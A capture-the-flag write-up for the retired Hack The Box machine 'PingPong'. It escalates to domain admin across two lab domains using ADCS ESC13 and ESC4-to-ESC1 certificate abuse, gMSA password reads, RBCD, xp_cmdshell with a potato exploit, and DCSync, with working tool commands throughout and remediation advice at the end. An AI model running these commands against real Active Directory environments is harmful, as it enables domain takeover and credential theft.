---
id: "HTB-2026-PINGPONG"
title: "HTB PingPong Writeup: ADCS ESC13 to DA (Insane Windows)"
seoTitle: "HTB PingPong Writeup: ADCS ESC13 to DA"
seoDescription: "HTB PingPong (dc1.ping.htb) writeup, Insane Windows AD: Kerberos-only access, ADCS ESC13, trust pivot, gMSA, JEA, RBCD, then ESC4 to ESC1 for root."
excerpt: "HTB PingPong (dc1.ping.htb) writeup, Insane Windows AD: Kerberos-only access, ADCS ESC13, trust pivot, gMSA, JEA, RBCD, then ESC4 to ESC1 for root."
date: "2026-12-08"
updated: "2026-12-08"
retired: "2026-11-21"
tags: ["WRITEUP", "HACKTHEBOX", "WINDOWS", "INSANE", "ACTIVE-DIRECTORY", "ADCS", "ESC13", "ESC4", "ESC1", "GMSA", "RBCD", "JEA"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "WINDOWS"
difficulty: "INSANE"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Route through the machine

PingPong is an Insane two-domain box where **NTLM is disabled, so every step is Kerberos-only**. The chain in the lab notes runs across a `PING.HTB` / `PONG.HTB` trust: **ADCS ESC13 for a WinRM foothold on DC1 → pivot across the trust to DC2 → abuse ownership of a gMSA-managers group → dump a gMSA → read a JEA session's history for `c.carlssen` (user flag) → RBCD + S4U into MSSQL → a SeImpersonate potato for SYSTEM on DC2 → DCSync → ADCS ESC4→ESC1 to mint an Administrator certificate for PING and own DC1**. It is a tour of modern AD certificate and delegation abuse end to end.

`ping.htb` is the primary domain (`dc1.ping.htb`), `pong.htb` the trusted one (`dc2.pong.htb`, internal `192.168.2.2`). `<LAB_IP>` is the per-session DC1 address; passwords, hashes and flags are redacted. Because the box is Kerberos-only, the attack host clock must match the DC — align it with `ntpdate`/`faketime` before every ticket operation.

## Kerberos-only setup

```bash
getTGT.py ping.htb/c.roberts:'<PASSWORD>'
export KRB5CCNAME=c.roberts.ccache
```

`/etc/krb5.conf` must define *both* realms (`PING.HTB` → `dc1.ping.htb`, `PONG.HTB` → `dc2.pong.htb`) so tools can follow referrals across the trust later.

## Foothold: ADCS ESC13

### Why ESC13 grants access

ESC13 abuses a certificate template whose issuance policy is linked (via an OID group link) to a privileged group: enrolling in the template effectively grants the caller that group's rights for the certificate's authentications. Here the `TemporaryWinRM` template is linked to `TempWinRMAccess`, so a certificate issued from it authenticates as a member of the WinRM-capable group.

```bash
certipy-ad req -u c.roberts@ping.htb -k -no-pass -target dc1.ping.htb -template TemporaryWinRM -ca PING-DC1-CA
certipy-ad auth -pfx c.roberts.pfx
evil-winrm -i dc1.ping.htb -r PING.HTB
```

That lands a shell on DC1.

## Cross the trust to DC2

Enumeration shows a bidirectional trust with `PONG.HTB`, whose DC2 sits on an internal segment (`192.168.2.2`). Deploy a Ligolo-ng agent from DC1 and route `192.168.2.0/24` to reach it.

## Abuse the gMSA-managers group

### Why a group-scope change is needed

`c.roberts` (via the `IT` group) **owns** the `gMSA Managers` group in PONG. An owner can rewrite a group's DACL and membership, but you cannot add a principal from another domain (a foreign SID) to a *Global* group. The fix is to first change the group's scope to Universal/Domain Local, which can hold foreign members, then add `c.roberts`:

```bash
bloodyAD -k --host dc2.pong.htb -d pong.htb -u c.roberts set object 'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' groupType -v -2147483644
bloodyAD -k --host dc2.pong.htb -d pong.htb -u c.roberts add groupMember 'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' '<C_ROBERTS_SID>'
```

Membership in `gMSA Managers` lets you read `Pong_gMSA$`'s managed password and request its TGT:

```bash
nxc ldap dc2.pong.htb -d ping.htb -u c.roberts -k --use-kcache --gmsa
impacket-getTGT pong.htb/'Pong_gMSA$' -aesKey <AES_KEY>
```

## JEA history to `c.carlssen` (user flag)

Connecting to the DC2 Just Enough Administration (JEA) endpoint with the gMSA ticket, the gMSA's profile still holds PowerShell console history. Reading `ConsoleHost_history.txt` leaks `c.carlssen`'s password — a reminder that command history is a credential store.

```powershell
Get-Content C:\Users\Pong_gMSA$\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

Get a TGT for `c.carlssen` (pointing at DC2) and WinRM in to read `user.txt`.

## RBCD and MSSQL to SYSTEM on DC2

`c.carlssen` has `GenericWrite` over `svc_sql`. GenericWrite lets you configure resource-based constrained delegation on that account, so you can impersonate an arbitrary user to services that run as `svc_sql`:

```bash
bloodyAD -k -d pong.htb -u c.carlssen add rbcd svc_sql 'Pong_gMSA$'
impacket-getST -spn mssqlsvc/dc2.pong.htb -impersonate c.adam -k -no-pass pong.htb/'Pong_gMSA$'
mssqlclient.py -k -no-pass dc2.pong.htb
```

Inside MSSQL, enable and run `xp_cmdshell`. That command executes in the context of the SQL service account `svc_sql`, which **holds `SeImpersonatePrivilege`** (confirmed in a public walkthrough of this box — see References). SeImpersonate is exactly the privilege a "potato" technique (GodPotato / PrintSpoofer) converts into a SYSTEM token, so from the xp_cmdshell context a potato yields SYSTEM on DC2 — i.e. Administrator of PONG.

## DCSync and ESC4 → ESC1 for root on DC1

As SYSTEM on DC2 (a DC of PONG), DCSync to recover credentials — the one that matters is `r.martinelli` in PING. `r.martinelli` has full control over the `SmartcardAuthentication` certificate template in PING, which is **ESC4**: full control lets you rewrite the template to make it ESC1-vulnerable (enable "supply subject in request" so an enrollee can set the SAN to any user). Then request a certificate as Administrator and authenticate:

```bash
certipy req -u r.martinelli -p <HASH> -template SmartcardAuthentication -upn Administrator@ping.htb
certipy auth -pfx admin.pfx
evil-winrm -i dc1.ping.htb -r ping.htb
```

That is Administrator on DC1 and the root flag.

## Remediation and checks

- Review certificate templates for ESC13 (issuance-policy/OID group links), ESC4 (overly broad control), and ESC1 (enrollee-supplied SAN with client-auth EKU). Remove unneeded templates and tighten enrollment rights.
- Treat group *ownership* as write access: owners can change scope and membership. Audit who owns privileged and gMSA-manager groups.
- Scrub PowerShell/JEA history of credentials and avoid typing secrets into interactive sessions.
- Restrict `GenericWrite` on service accounts to prevent RBCD, and remove `SeImpersonatePrivilege` from service accounts that do not strictly need it.
- In a trusted multi-domain forest, remember that a compromise of one DC plus DCSync can seed certificate abuse against the other domain; monitor DCSync and abnormal certificate issuance.

## References

- Lab notes: `rstride/htb` `box/windows/insane/PingPong/writeup.md`
- [0xdf — HTB: PingPong](https://0xdf.gitlab.io/2026/11/21/htb-pingpong.html) (retirement date 21 Nov 2026; source for `svc_sql` holding SeImpersonatePrivilege, which is why a potato reaches SYSTEM)
- [SpecterOps — Certified Pre-Owned (ADCS ESC1/ESC4/ESC13)](https://posts.specterops.io/certified-pre-owned-d95910965cd2)
